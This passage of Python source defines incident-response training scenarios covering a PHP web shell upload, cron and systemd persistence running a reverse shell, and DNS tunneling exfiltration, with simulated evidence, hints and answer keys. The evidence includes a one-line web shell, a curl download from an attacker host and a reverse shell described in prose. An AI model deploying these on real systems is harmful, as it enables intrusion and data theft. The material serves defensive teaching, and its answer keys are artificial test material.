            accepted_findings_keywords=["sqli", "500", "failed", "upload_avatar.php", "200", "post"],
            unsupported_claims_warning=["Claiming database was dumped when logs show 500 error"],
        ),
        GuidedStep(
            step_id="evidence_analysis",
            order=2,
            title="Web Shell Analysis & Post-Exploitation",
            prompt="Analyze ART-WEB-01 and ART-WEB-02. What file was uploaded, what does its code do, and what specific commands did the attacker execute?",
            objective="Evaluate web shell capability and enumerate executed operating system commands.",
            simplification_levels=[
                "Analogy: The attacker slipped a remote-control device into the upload slot and used it to send shell commands.",
                "Decomposition: File is cmd.php with system($_GET['cmd']). Commands executed: whoami, cat /etc/passwd, curl agent download.",
                "Minimal: Uploaded cmd.php (web shell). Attacker ran whoami, cat /etc/passwd, and downloaded /tmp/agent from 198.51.100.77:9001.",
            ],
            guiding_hints=[
                "Check the query parameters in ART-WEB-01 after cmd.php?cmd=.",
                "Read the PHP code in ART-WEB-02.",
            ],
            required_evidence_ids=["ART-WEB-01", "ART-WEB-02"],
            accepted_findings_keywords=["cmd.php", "system", "whoami", "passwd", "curl", "agent", "shell"],
            unsupported_claims_warning=["Claiming the attacker used an SSH zero-day when HTTP web shell is evident"],
        ),
        GuidedStep(
            step_id="hypothesis_eval",
            order=3,
            title="Hypothesis Validation & Refutation",
            prompt="Which hypothesis (H1, H2, or H3) explains this breach? Cite evidence IDs showing why SQLi (H2) was not the root cause.",
            objective="Formulate accurate root cause attribution and debunk SQLi misconception using status codes.",
            simplification_levels=[
                "Analogy: Don't blame the locked window when the burglar walked through the open side door.",
                "Decomposition: H1 is confirmed because the successful compromise was the uploaded web shell. H2 is refuted by 500 errors in lines 1-2.",
                "Minimal: H1 is correct. H2 is disproven because SQLi failed (HTTP 500). H3 is disproven by low request volume and active execution.",
            ],
            guiding_hints=["Highlight the difference between HTTP 500 on catalog.php and HTTP 200 on upload_avatar.php and cmd.php."],
            required_evidence_ids=["ART-WEB-01", "ART-WEB-02"],
            accepted_findings_keywords=["H1", "refuted", "500", "upload", "web shell"],
            unsupported_claims_warning=["Stating customer credit cards were leaked without database access evidence"],
        ),
        GuidedStep(
            step_id="containment",
            order=4,
            title="Web Server Containment Actions",
            prompt="What immediate containment steps must be taken on the web server to neutralize the web shell and stop the downloaded agent?",
            objective="Quarantine malicious files, terminate rogue processes, and restrict upload directory.",
            simplification_levels=[
                "Analogy: Delete the intruder's remote control, stop any background programs they started, and lock the upload slot.",
                "Decomposition: 1. Delete /var/www/html/uploads/avatars/cmd.php. 2. Kill rogue /tmp/agent process. 3. Block attacker IP 198.51.100.77.",
                "Minimal: Remove cmd.php, terminate downloaded agent process in /tmp, block 198.51.100.77, temporarily disable avatar upload endpoint.",
            ],
            guiding_hints=[
                "What file in uploads needs immediate deletion/quarantine?",
                "What binary was downloaded to /tmp in the last log line?",
            ],
            required_evidence_ids=["ART-WEB-01", "ART-WEB-02"],
            accepted_findings_keywords=["delete", "remove", "cmd.php", "agent", "kill", "block", "198.51.100.77"],
            unsupported_claims_warning=["Formatting the server without archiving logs and artifacts for forensics"],
        ),
        GuidedStep(
            step_id="recommendations",
            order=5,
            title="Configuration & Application Hardening",
            prompt="Based on the Nginx configuration defect in ART-WEB-03 and the application vulnerability, what permanent hardening controls should be implemented?",
            objective="Recommend web server execution prevention in uploads directory, file extension validation, and WAF rules.",
            simplification_levels=[
                "Analogy: Make a rule that anything in the storage room is treated as inert paper, never as an executable program.",
                "Decomposition: 1. Configure Nginx location /uploads/ to return 403 for .php. 2. Validate file types by magic bytes, not extension. 3. Store uploads outside webroot or on S3.",
                "Minimal: Disable PHP execution in /uploads/ directory, validate MIME types and strip metadata, store uploads outside web root.",
            ],
            guiding_hints=[
                "Look at ART-WEB-03: how should Nginx treat `.php` files inside `/uploads/`?",
                "How should the backend upload script validate uploaded files?",
            ],
            required_evidence_ids=["ART-WEB-03"],
            accepted_findings_keywords=["disable php", "fastcgi", "uploads", "mime", "magic bytes", "webroot", "waf"],
            unsupported_claims_warning=["Simply renaming the upload directory"],
        ),
    ],
    answer_key=ScenarioAnswerKey(
        primary_root_cause="Unrestricted file upload vulnerability in /admin/upload_avatar.php coupled with misconfigured web server allowing PHP execution inside the public /uploads/ directory.",
        attack_vector="HTTP POST to unrestricted upload endpoint; subsequent HTTP GET requests executing arbitrary OS commands via web shell.",
        compromised_entities=["www-data service account", "web server filesystem (/uploads/avatars/cmd.php, /tmp/agent)", "/etc/passwd"],
        indicators_of_compromise=[
            "198.51.100.77 (Attacker Source IP)",
            "198.51.100.77:9001/agent (Staged Adversary Payload)",
            "/uploads/avatars/cmd.php (Web Shell Artifact)",
            "/tmp/agent (Downloaded Malicious Binary)",
        ],
        correct_hypotheses=["H1"],
        invalid_hypotheses=["H2", "H3"],
        critical_evidence_ids=["ART-WEB-01", "ART-WEB-02", "ART-WEB-03"],
        required_containment_actions=[
            "Remove or quarantine malicious web shell (/var/www/html/uploads/avatars/cmd.php)",
            "Identify and terminate rogue process /tmp/agent (pkill -f agent)",
            "Block IP 198.51.100.77 on host firewall and Cloudflare/WAF",
            "Temporarily disable POST /admin/upload_avatar.php endpoint until patched",
            "Review web server connections for any active reverse shells to 198.51.100.77",
        ],
        required_defensive_recommendations=[
            "Configure Nginx to forbid PHP script execution inside /uploads/ (location ^~ /uploads/ { location ~ \\.php$ { deny all; } })",
            "Store user-uploaded content in an external object store (S3/GCS) or outside web document root with strictly inert headers",
            "Implement server-side file inspection validating magic byte file signatures, re-encoding images, and generating randomized filenames",
            "Patch SQL injection vulnerability on catalog.php using parameterized queries / prepared statements",
            "Run web server with minimal privileges and read-only filesystem where possible",
        ],
        unsupported_assumptions=[
            "Attacker stole all database user passwords via SQL injection (SQLi probes returned 500 error)",
            "Attacker gained root privileges (commands executed as www-data without root escalation evidence)",
        ],
    ),
)


# ==============================================================================
# SCENARIO 4: Suspected Endpoint Persistence
# ==============================================================================
SCENARIO_PERSISTENCE = InvestigationScenario(
    id="scenario_endpoint_persistence",
    title="Investigation: Hidden Cron & Systemd Endpoint Persistence",
    difficulty="intermediate",
    estimated_duration_minutes=30,
    category="endpoint_forensics",
    brief=(
        "Following remediation of a perimeter web vulnerability, security monitoring flagged periodic outbound TCP connections "
        "every 10 minutes from internal host `srv-app-02` (10.0.3.15) to an external IP on port 4444. "
        "Investigate the crontabs, systemd service units, and active process tree to detect how persistence was maintained, "
        "locate the persistence scripts, analyze their behavior, and completely eradicate the backdoor."
    ),
    learning_objectives=[
        "Identify unauthorized cron entries across system directories (/etc/cron.d/)",
        "Audit rogue systemd service units masquerading as legitimate maintenance daemons",
        "Inspect hidden reverse shell scripts and associated process trees",
        "Perform full eradication across dual persistence layers",
    ],
    artifacts=[
        EvidenceArtifact(
            id="ART-PERS-01",
            title="System Cron Directory Inspection (/etc/cron.d/sys-update-check)",
            artifact_type="file_content",
            source="/etc/cron.d/sys-update-check",
            timestamp_hint="File mtime: 2026-11-13T22:15:00Z",
            description="Suspicious file located in system crontab directory.",
            key_indicators=["sys-update-check", "/var/tmp/.syscheck.sh", "*/10 * * * * root"],
            content=(
                f"{SAFETY_WATERMARK}"
                "# /etc/cron.d/sys-update-check\n"
                "# System maintenance routine\n"
                "SHELL=/bin/bash\n"
                "PATH=/sbin:/bin:/usr/sbin:/usr/bin\n"
                "*/10 * * * * root /var/tmp/.syscheck.sh >/dev/null 2>&1\n"
            ),
        ),
        EvidenceArtifact(
            id="ART-PERS-02",
            title="Hidden Persistence Script (/var/tmp/.syscheck.sh)",
            artifact_type="file_content",
            source="/var/tmp/.syscheck.sh",
            timestamp_hint="File mtime: 2026-11-13T22:14:30Z",
            description="Content of the hidden script executed by the cron job.",
            key_indicators=["network tool starting a shell", "198.51.100.99", "4444", ".syscheck.sh"],
            content=(
                f"{SAFETY_WATERMARK}"
                "# Inert simulation artifact (described in words, not runnable)\n"
                "# Script summary: it checks whether a connection to 198.51.100.99 on port 4444\n"
                "# is already running. If not, it starts a network tool in the background that\n"
                "# connects out to that address and attaches a command shell to the connection.\n"
            ),
        ),
        EvidenceArtifact(
            id="ART-PERS-03",
            title="Masquerading Systemd Service Unit",
            artifact_type="config",
            source="/etc/systemd/system/network-time-sync.service",
            timestamp_hint="Unit file installed: 2026-11-13T22:16:10Z",
            description="Rogue service unit configured to start on boot.",
            key_indicators=["network-time-sync.service", "ExecStart=/var/tmp/.syscheck.sh", "Restart=always"],
            content=(
                f"{SAFETY_WATERMARK}"
                "[Unit]\n"
                "Description=Network Time Synchronization Daemon\n"
                "After=network.target\n\n"
                "[Service]\n"
                "Type=simple\n"
                "ExecStart=/var/tmp/.syscheck.sh\n"
                "Restart=always\n"
                "RestartSec=60\n\n"
                "[Install]\n"
                "WantedBy=multi-user.target\n"
            ),
        ),
        EvidenceArtifact(
            id="ART-PERS-04",
            title="Active Process List Excerpt (`ps aux`)",
            artifact_type="process_list",
            source="Process table snapshot",
            timestamp_hint="Snapshot time: 2026-11-14T06:00:00Z",
            description="Snapshot of running processes on srv-app-02.",
            key_indicators=["PID 4192", "root", "network tool with a shell attached, connected out to 198.51.100.99:4444"],
            content=(
                f"{SAFETY_WATERMARK}"
                "USER       PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND\n"
                "root         1  0.0  0.2 168340 11200 ?        Ss   Nov13   0:04 /sbin/init\n"
                "root       412  0.0  0.1  72300  4100 ?        Ss   Nov13   0:01 /usr/sbin/cron -f\n"
                "root      4192  0.0  0.0  14500  2100 ?        S    05:50   0:00 [network tool; shell attached; outbound connection to 198.51.100.99:4444]\n"
                "www-data  5120  0.1  0.8 245000 32400 ?        S    05:55   0:02 /usr/sbin/apache2 -k start\n"
            ),
        ),
    ],
    hypotheses=[
        HypothesisOption(
            id="H1",
            statement="Adversary established dual persistence using both a recurring root crontab and a masqueraded systemd service executing a hidden reverse shell in /var/tmp.",
            is_valid_root_cause=True,
            plausibility_rationale="Evidence documents both /etc/cron.d/sys-update-check and /etc/systemd/system/network-time-sync.service executing /var/tmp/.syscheck.sh.",
            refutation_or_proof="Proven by ART-PERS-01 (cron entry), ART-PERS-02 (script payload), ART-PERS-03 (systemd unit), and ART-PERS-04 (running nc process).",
            required_evidence_ids=["ART-PERS-01", "ART-PERS-02", "ART-PERS-03", "ART-PERS-04"],
        ),
        HypothesisOption(
            id="H2",
            statement="Legitimate NTP network time synchronization daemon running as intended.",
            is_valid_root_cause=False,
            plausibility_rationale="The systemd service description is 'Network Time Synchronization Daemon'.",
            refutation_or_proof="Refuted by ART-PERS-02 and ART-PERS-03: ExecStart points to /var/tmp/.syscheck.sh which starts a network tool that connects out to an external IP and attaches a shell, not an NTP protocol daemon.",
            required_evidence_ids=["ART-PERS-02", "ART-PERS-03"],
        ),
        HypothesisOption(
            id="H3",
            statement="In-memory only ephemeral shell with no persistent artifacts on the filesystem.",
            is_valid_root_cause=False,
            plausibility_rationale="Netcat was running in memory.",
            refutation_or_proof="Refuted by ART-PERS-01 and ART-PERS-03: persistent on-disk artifacts exist in /etc/cron.d/, /etc/systemd/system/, and /var/tmp/.",
            required_evidence_ids=["ART-PERS-01", "ART-PERS-03"],
        ),
    ],
    guided_steps=[
        GuidedStep(
            step_id="triage",
            order=1,
            title="Persistence Mechanism Discovery",
            prompt="Inspect ART-PERS-01 and ART-PERS-03. What two persistence mechanisms did the attacker configure, what file do they both execute, and what user privileges do they run with?",
            objective="Identify dual persistence mechanisms (cron and systemd) and target payload.",
            simplification_levels=[
                "Analogy: The intruder set two alarm clocks: one on the wall (cron) and one under the bed (systemd), both set to ring the same hidden phone.",
                "Decomposition: 1. /etc/cron.d/sys-update-check runs every 10 mins as root. 2. network-time-sync.service runs as root on boot. Both execute /var/tmp/.syscheck.sh.",
                "Minimal: Mechanisms: cron job and systemd service. Executed file: /var/tmp/.syscheck.sh. Privileges: root.",
            ],
            guiding_hints=[
                "Check the schedule in ART-PERS-01.",
                "Check the ExecStart line in ART-PERS-03.",
            ],
            required_evidence_ids=["ART-PERS-01", "ART-PERS-03"],
            accepted_findings_keywords=["cron", "systemd", "/var/tmp/.syscheck.sh", "root", "persistence"],
            unsupported_claims_warning=["Claiming Windows Registry keys were modified on a Linux server"],
        ),
        GuidedStep(
            step_id="evidence_analysis",
            order=2,
            title="Payload & Process Analysis",
            prompt="Examine ART-PERS-02 and ART-PERS-04. What does the script do, what remote IP and port does it connect to, and what process was running in the process list?",
            objective="Analyze reverse shell command parameters and match with active PID.",
            simplification_levels=[
                "Analogy: The script dials out to an external phone number (198.51.100.99:4444) and hands over a microphone (bash shell).",
                "Decomposition: Script starts a network tool that connects out to 198.51.100.99 on port 4444 and attaches a shell to it. Process list shows PID 4192 doing this.",
                "Minimal: Script opens an outbound connection with a shell attached (a reverse shell) to 198.51.100.99:4444. Active process is PID 4192.",
            ],
            guiding_hints=[
                "Look at what the network tool in ART-PERS-02 is told to do.",
                "Find PID 4192 in ART-PERS-04.",
            ],
            required_evidence_ids=["ART-PERS-02", "ART-PERS-04"],
            accepted_findings_keywords=["netcat", "nc", "198.51.100.99", "4444", "reverse shell", "4192"],
            unsupported_claims_warning=["Claiming it was an encrypted SSH tunnel when nc was used"],
        ),
        GuidedStep(
            step_id="hypothesis_eval",
            order=3,
            title="Hypothesis Evaluation & Masquerade Detection",
            prompt="Select the valid hypothesis (H1, H2, or H3). Explain why H2 (legitimate NTP service) is refuted by citing specific evidence.",
            objective="Prove H1 and refute NTP masquerading using script contents.",
            simplification_levels=[
                "Analogy: The box is labeled 'Time Clock' on the outside, but inside is an unauthorized wiretap.",
                "Decomposition: H2 is refuted because the service file points to /var/tmp/.syscheck.sh, which launches a netcat reverse shell instead of ntpd/chrony.",
                "Minimal: H1 is correct. H2 is refuted because the script runs netcat reverse shell, masquerading as NTP.",
            ],
            guiding_hints=["Cite ART-PERS-02 and ART-PERS-03."],
            required_evidence_ids=["ART-PERS-01", "ART-PERS-02", "ART-PERS-03"],
            accepted_findings_keywords=["H1", "masquerade", "refuted", "netcat", "reverse shell"],
            unsupported_claims_warning=["Guessing without evidence that the attacker was a disgruntled employee"],
        ),
        GuidedStep(
            step_id="containment",
            order=4,
            title="Complete Eradication Order of Operations",
            prompt="If an analyst only kills the process and deletes the cron file, what will happen? What is the complete eradication sequence required to remove this backdoor permanently?",
            objective="Demonstrate thorough eradication across multiple persistence vectors.",
            simplification_levels=[
                "Analogy: If you pluck only one weed head, the second root (systemd) will sprout it right back up on reboot.",
                "Decomposition: If you only kill the process, systemd Restart=always or the cron job will respawn it within 10 minutes. Sequence: stop service, disable unit, remove cron, remove script, kill process.",
                "Minimal: Stop & disable systemd unit, delete service file, delete cron file, delete /var/tmp/.syscheck.sh, kill PID 4192, block IP.",
            ],
            guiding_hints=[
                "What does `Restart=always` in ART-PERS-03 do if you kill the process?",
                "List all 4 locations where artifacts must be removed.",
            ],
            required_evidence_ids=["ART-PERS-01", "ART-PERS-02", "ART-PERS-03", "ART-PERS-04"],
            accepted_findings_keywords=["disable", "systemctl", "cron", "kill", "remove", "respawn", "eradication"],
            unsupported_claims_warning=["Claiming only killing the process is sufficient"],
        ),
        GuidedStep(
            step_id="recommendations",
            order=5,
            title="Defensive Hardening & Integrity Monitoring",
            prompt="What security controls should be deployed on this host to detect and prevent unauthorized cron jobs, systemd services, and scripts in /tmp?",
            objective="Recommend file integrity monitoring, mount restrictions (noexec), and egress filtering.",
            simplification_levels=[
                "Analogy: Put a security seal on system directories and make /tmp a read-only scratchpad where programs cannot run.",
                "Decomposition: 1. Mount /var/tmp and /tmp with `noexec,nosuid,nodev`. 2. Deploy File Integrity Monitoring (AIDE/Tripwire/Auditd). 3. Restrict egress port 4444.",
                "Minimal: Mount /var/tmp with noexec, deploy auditd/AIDE file integrity monitoring on /etc/, block outbound unauthorized ports.",
            ],
            guiding_hints=[
                "How can /var/tmp mount options stop scripts from executing?",
                "What monitoring tool tracks file changes in /etc/cron* and /etc/systemd/?",
            ],
            required_evidence_ids=["ART-PERS-01", "ART-PERS-03"],
            accepted_findings_keywords=["noexec", "auditd", "file integrity", "aide", "egress", "firewall", "tripwire"],
            unsupported_claims_warning=["Suggesting deleting systemd from the operating system"],
        ),
    ],
    answer_key=ScenarioAnswerKey(
        primary_root_cause="Adversary gained root privileges following initial access and established dual persistence via an unauthorized cron entry and masqueraded systemd service executing a netcat reverse shell script.",
        attack_vector="Execution of staging script from world-writable /var/tmp directory; installation of root-level scheduled persistence.",
        compromised_entities=["srv-app-02", "root cron directory (/etc/cron.d/)", "systemd unit directory (/etc/systemd/system/)", "/var/tmp/.syscheck.sh"],
        indicators_of_compromise=[
            "198.51.100.99:4444 (Attacker C2 Listener)",
            "/etc/cron.d/sys-update-check (Malicious Cron Unit)",
            "/etc/systemd/system/network-time-sync.service (Masqueraded Service)",
            "/var/tmp/.syscheck.sh (Reverse Shell Script)",
            "PID 4192 (network tool with a shell attached)",
        ],
        correct_hypotheses=["H1"],
        invalid_hypotheses=["H2", "H3"],
        critical_evidence_ids=["ART-PERS-01", "ART-PERS-02", "ART-PERS-03", "ART-PERS-04"],
        required_containment_actions=[
            "Stop the rogue systemd service: systemctl stop network-time-sync.service",
            "Disable and remove the rogue systemd unit: systemctl disable network-time-sync.service && rm /etc/systemd/system/network-time-sync.service",
            "Reload systemd daemon: systemctl daemon-reload",
            "Remove the malicious cron job: rm /etc/cron.d/sys-update-check",
            "Terminate active rogue process: kill -9 4192",
            "Remove malicious payload: rm /var/tmp/.syscheck.sh",
            "Block outbound IP 198.51.100.99 and port 4444 at firewall",
        ],
        required_defensive_recommendations=[
            "Mount /tmp and /var/tmp with 'noexec,nosuid,nodev' options in /etc/fstab to prevent execution of staging binaries",
            "Deploy Linux auditd rules monitoring writes to /etc/cron* and /etc/systemd/system/",
            "Implement File Integrity Monitoring (FIM via AIDE, Wazuh, or Tripwire) on critical system directories",
            "Enforce strict egress firewall filtering allowing only required outbound ports (HTTP/HTTPS) and blocking raw shell egress",
            "Remove or restrict netcat (/bin/nc) binary or enforce AppArmor/SELinux profiles on network daemons",
        ],
        unsupported_assumptions=[
            "Attacker was an authorized system administrator (cron and masquerade indicate unauthorized adversary)",
            "Attacker infected UEFI/BIOS firmware (no firmware evidence; persistence is standard userspace cron/systemd)",
        ],
    ),
)


# ==============================================================================
# SCENARIO 5: DNS Anomalies & Suspicious Outbound Connections
# ==============================================================================
SCENARIO_DNS = InvestigationScenario(
    id="scenario_dns_tunneling",
    title="Investigation: DNS Tunneling & Covert Data Exfiltration",
    difficulty="advanced",
    estimated_duration_minutes=35,
    category="network_dns",
    brief=(
        "Network monitoring flagged anomalous outbound UDP port 53 traffic volume originating from internal database workstation "
        "`wrk-db-04` (192.168.10.45). Egress traffic bypasses the web proxy and displays high query frequency with unusually long, "
        "high-entropy subdomains. Investigate DNS query logs, sample decoded payloads, and firewall flows to identify the covert channel, "
        "measure exfiltration impact, and formulate perimeter containment."
    ),
    learning_objectives=[
        "Identify characteristics of DNS tunneling (subdomain entropy, high query rate, non-standard record types like TXT)",
        "Decode base64/hex-encoded data fragments embedded in DNS queries",
        "Correlate DNS exfiltration queries with host network flows",
        "Implement DNS Response Policy Zones (RPZ) and egress restrictions",
    ],
    artifacts=[
        EvidenceArtifact(
            id="ART-DNS-01",
            title="Internal DNS Resolver Query Log Extract",
            artifact_type="log",
            source="/var/log/named/queries.log",
            timestamp_hint="2026-11-14T07:15:00Z - 07:16:30Z",
            description="DNS server query log showing rapid requests from internal host 192.168.10.45.",
            key_indicators=["192.168.10.45", "tunnel.data-exfil.net", "TXT", "high entropy"],
            content=(
                f"{SAFETY_WATERMARK}"
                "14-Nov-2026 07:15:02.112 queries: info: client @0x7f81 192.168.10.45#51402: query: MTI4LjAwMS5jdXN0b21lci5jc3Y=.tunnel.data-exfil.net IN TXT + (192.168.10.2)\n"
                "14-Nov-2026 07:15:02.340 queries: info: client @0x7f81 192.168.10.45#51403: query: Q0NTX1BBQ0tFVF8wMV9FWEZJTA==.tunnel.data-exfil.net IN TXT + (192.168.10.2)\n"
                "14-Nov-2026 07:15:02.589 queries: info: client @0x7f81 192.168.10.45#51404: query: Q1ZWV19OT1RFU18yMDI2LnBkZg==.tunnel.data-exfil.net IN TXT + (192.168.10.2)\n"
                "14-Nov-2026 07:15:02.810 queries: info: client @0x7f81 192.168.10.45#51405: query: cGFzc3dvcmRfc3RvcmUudHh0.tunnel.data-exfil.net IN TXT + (192.168.10.2)\n"
                "14-Nov-2026 07:15:03.045 queries: info: client @0x7f81 192.168.10.45#51406: query: Q1VTVE9NRVJfREJfRVhQT1JUA==.tunnel.data-exfil.net IN TXT + (192.168.10.2)\n"
            ),
        ),
        EvidenceArtifact(
            id="ART-DNS-02",
            title="Analyst Decoded Subdomain Payload Sample",
            artifact_type="file_content",
            source="Manual Base64 decoding of query labels from ART-DNS-01",
            timestamp_hint="Analysis performed: 2026-11-14T07:25:00Z",
            description="Decoded plain-text labels extracted from the DNS query prefixes.",
            key_indicators=["customer.csv", "CCS_PACKET_01", "password_store.txt", "CUSTOMER_DB_EXPORT"],
            content=(
                f"{SAFETY_WATERMARK}"
                "# Decoded query prefixes from ART-DNS-01:\n"
                "Label 1: 'MTI4LjAwMS5jdXN0b21lci5jc3Y=' -> '128.001.customer.csv'\n"
                "Label 2: 'Q0NTX1BBQ0tFVF8wMV9FWEZJTA==' -> 'CCS_PACKET_01_EXFIL'\n"
                "Label 3: 'Q1ZWV19OT1RFU18yMDI2LnBkZg==' -> 'CVVW_NOTES_2026.pdf'\n"
                "Label 4: 'cGFzc3dvcmRfc3RvcmUudHh0'       -> 'password_store.txt'\n"
                "Label 5: 'Q1VTVE9NRVJfREJfRVhQT1JUA==' -> 'CUSTOMER_DB_EXPORT'\n"
            ),
        ),
        EvidenceArtifact(
            id="ART-DNS-03",
            title="Perimeter Firewall Outbound Flow Summary",
            artifact_type="network_flow",
            source="Palo Alto / Fortinet Egress NetFlow Log",
            timestamp_hint="2026-11-14T07:10:00Z - 07:20:00Z",
            description="Aggregated outbound network flow records for source host 192.168.10.45.",
            key_indicators=["192.168.10.45", "UDP/53", "203.0.113.53", "Direct Outbound DNS"],
            content=(
                f"{SAFETY_WATERMARK}"
                "Timestamp            SrcIP          SrcPort DstIP          DstPort Proto Bytes  Packets Action\n"
                "2026-11-14 07:14:58  192.168.10.45  51401   192.168.10.2   53      UDP   145000 1200    ALLOW\n"
                "2026-11-14 07:15:10  192.168.10.45  52199   203.0.113.53   53      UDP   842000 6800    ALLOW\n"
                "2026-11-14 07:18:22  192.168.10.45  52210   203.0.113.53   53      UDP   910400 7100    ALLOW\n"
            ),
        ),
    ],
    hypotheses=[
        HypothesisOption(
            id="H1",
            statement="Covert DNS tunneling exfiltration channel active on 192.168.10.45 encoding sensitive filenames and data chunks into TXT queries to data-exfil.net.",
            is_valid_root_cause=True,
            plausibility_rationale="High entropy TXT queries, high frequency, base64 payload containing customer.csv and password_store.txt.",
            refutation_or_proof="Proven by ART-DNS-01 (query patterns), ART-DNS-02 (decoded data chunks), and ART-DNS-03 (high-volume direct UDP 53 egress).",
            required_evidence_ids=["ART-DNS-01", "ART-DNS-02", "ART-DNS-03"],
        ),
        HypothesisOption(
            id="H2",
            statement="Internal recursive DNS resolver loop causing query storm and caching failure.",
            is_valid_root_cause=False,
            plausibility_rationale="The query log shows thousands of rapid DNS queries.",
            refutation_or_proof="Refuted by ART-DNS-02: the queries contain base64 encoded sensitive internal files (customer.csv, password_store.txt), which does not occur in a benign DNS loop.",
            required_evidence_ids=["ART-DNS-01", "ART-DNS-02"],
        ),
        HypothesisOption(
            id="H3",
            statement="Normal web browsing activity generating standard A and AAAA record queries.",
            is_valid_root_cause=False,
            plausibility_rationale="Users generate DNS queries during everyday operations.",
            refutation_or_proof="Refuted by ART-DNS-01 and ART-DNS-03: queries are TXT records with high-entropy labels sent directly to external IP 203.0.113.53 at anomalous volume.",
            required_evidence_ids=["ART-DNS-01", "ART-DNS-03"],
        ),
    ],
    guided_steps=[
        GuidedStep(
            step_id="triage",
            order=1,
            title="DNS Query Anomaly Identification",
            prompt="Analyze ART-DNS-01. What internal client IP sent the queries, what anomalous record type was requested, and what domain suffix was targeted?",
            objective="Identify source host, unusual record type (TXT), and exfiltration apex domain.",
            simplification_levels=[
                "Analogy: Someone is using the company postal mail to send secret microfilms by sticking long codes onto envelope flaps.",
                "Decomposition: Look at client IP (192.168.10.45), record type (TXT instead of standard A), and target domain (tunnel.data-exfil.net).",
                "Minimal: Client: 192.168.10.45. Record type: TXT. Domain: tunnel.data-exfil.net.",
            ],
            guiding_hints=[
                "Notice the record type after the domain name in ART-DNS-01 (e.g. IN TXT).",
                "Check the client IP address in the log prefix.",
            ],
            required_evidence_ids=["ART-DNS-01"],
            accepted_findings_keywords=["192.168.10.45", "txt", "tunnel.data-exfil.net", "entropy", "exfiltration"],
            unsupported_claims_warning=["Claiming it was standard HTTPS web traffic"],
        ),
        GuidedStep(
            step_id="evidence_analysis",
            order=2,
            title="Payload Decoding & Data Exposure Assessment",
            prompt="Review the decoded payload sample in ART-DNS-02 and the firewall flows in ART-DNS-03. What type of sensitive data was exfiltrated, and how did the host bypass the internal resolver?",
            objective="Confirm data exfiltration via base64 decoding and detect direct external DNS egress.",
            simplification_levels=[
                "Analogy: The codes were decoded to reveal filenames like customer passwords and credit card lists.",
                "Decomposition: ART-DNS-02 reveals customer.csv and password_store.txt. ART-DNS-03 shows host sent direct UDP 53 packets to external IP 203.0.113.53.",
                "Minimal: Decoded data shows customer.csv and password_store.txt. Host bypassed internal DNS by sending UDP 53 directly to external 203.0.113.53.",
            ],
            guiding_hints=[
                "What filenames were revealed in ART-DNS-02?",
                "In ART-DNS-03, which destination IP was contacted on port 53 besides the internal resolver?",
            ],
            required_evidence_ids=["ART-DNS-02", "ART-DNS-03"],
            accepted_findings_keywords=["customer.csv", "password_store.txt", "203.0.113.53", "direct", "bypass", "exfiltrated"],
            unsupported_claims_warning=["Claiming files were transferred via BitTorrent"],
        ),
        GuidedStep(
            step_id="hypothesis_eval",
            order=3,
            title="Hypothesis Selection & Refutation",
            prompt="Select the valid hypothesis (H1, H2, or H3). Cite evidence IDs showing why H2 (resolver loop) is completely disproven.",
            objective="Confirm H1 (DNS tunneling) and cite decoded payload evidence against H2.",
            simplification_levels=[
                "Analogy: A broken machine makes random noise; a thief whispers specific stolen account numbers.",
                "Decomposition: H1 is confirmed because the query labels contain base64-encoded file contents. H2 is disproven by the presence of intentional stolen data.",
                "Minimal: H1 is correct. H2 is disproven by ART-DNS-02 containing sensitive filenames, not loop errors.",
            ],
            guiding_hints=["Cite ART-DNS-01 and ART-DNS-02 to demonstrate deliberate tunneling."],
            required_evidence_ids=["ART-DNS-01", "ART-DNS-02"],
            accepted_findings_keywords=["H1", "tunneling", "refuted", "base64", "covert channel"],
            unsupported_claims_warning=["Claiming the DNS server was physically stolen"],
        ),
        GuidedStep(
            step_id="containment",
            order=4,
            title="Network & Host Containment",
            prompt="What immediate network containment actions should be taken on the perimeter firewall and internal DNS resolvers to stop the ongoing exfiltration?",
            objective="Halt exfiltration via RPZ domain sinkholing, blocking external port 53 egress, and isolating host.",
            simplification_levels=[
                "Analogy: Cut the wire to the external server, block the fake address at the switchboard, and unplug the compromised laptop.",
                "Decomposition: 1. Isolate 192.168.10.45 from network. 2. Block domain data-exfil.net on internal DNS via RPZ. 3. Block outbound UDP 53 to 203.0.113.53.",
                "Minimal: Isolate host 192.168.10.45, block external UDP/TCP 53 at firewall except for approved resolvers, sinkhole *.data-exfil.net via RPZ.",
            ],
            guiding_hints=[
                "Should workstations ever talk directly to external IPs on UDP port 53?",
                "How do DNS administrators block malicious domains globally across the enterprise?",
            ],
            required_evidence_ids=["ART-DNS-01", "ART-DNS-03"],
            accepted_findings_keywords=["isolate", "rpz", "sinkhole", "block", "203.0.113.53", "data-exfil.net", "firewall"],
            unsupported_claims_warning=["Shutting down all internal corporate DNS servers"],
        ),
        GuidedStep(
            step_id="recommendations",
            order=5,
            title="Long-Term Architecture Hardening",
            prompt="What architectural DNS controls will permanently stop covert channels and rogue outbound DNS from internal workstations?",
            objective="Formulate egress restrictions (force internal resolvers), DNS security inspection, and high-entropy alerting.",
            simplification_levels=[
                "Analogy: Route all outbound mail through a single certified post office that checks for oversized letters and secret codes.",
                "Decomposition: 1. Strict firewall rule: only internal DNS servers may egress port 53. 2. Deploy DNS firewall/protective DNS (RPZ) inspecting query entropy and TXT volume. 3. Endpoint EDR to find tunneling tool.",
                "Minimal: Enforce firewall rule blocking workstation direct outbound DNS, deploy Protective DNS/EDR monitoring query entropy and length.",
            ],
            guiding_hints=[
                "Firewall policy: who is allowed to send UDP/TCP 53 to the Internet?",
                "What tool monitors query length and high Shannon entropy?",
            ],
            required_evidence_ids=["ART-DNS-03"],
            accepted_findings_keywords=["egress", "restrict", "internal resolver", "protective dns", "entropy", "edr", "rpz"],
            unsupported_claims_warning=["Disabling DNS lookup entirely across the company"],
        ),
    ],
    answer_key=ScenarioAnswerKey(
        primary_root_cause="Adversary malware on database workstation 192.168.10.45 established a covert DNS tunneling exfiltration channel abusing TXT record queries to bypass egress web proxy restrictions.",
        attack_vector="Unauthorized direct outbound UDP/53 connections from internal client to rogue external nameserver 203.0.113.53; covert channel encoding in subdomains.",
        compromised_entities=["wrk-db-04 (192.168.10.45)", "customer.csv database export", "password_store.txt"],
        indicators_of_compromise=[
            "203.0.113.53 (Rogue External DNS Nameserver)",
            "data-exfil.net and *.tunnel.data-exfil.net (Adversary Exfiltration Domain)",
            "192.168.10.45 (Compromised Internal Source Host)",
            "High-frequency base64-encoded TXT DNS queries",
        ],
        correct_hypotheses=["H1"],
        invalid_hypotheses=["H2", "H3"],
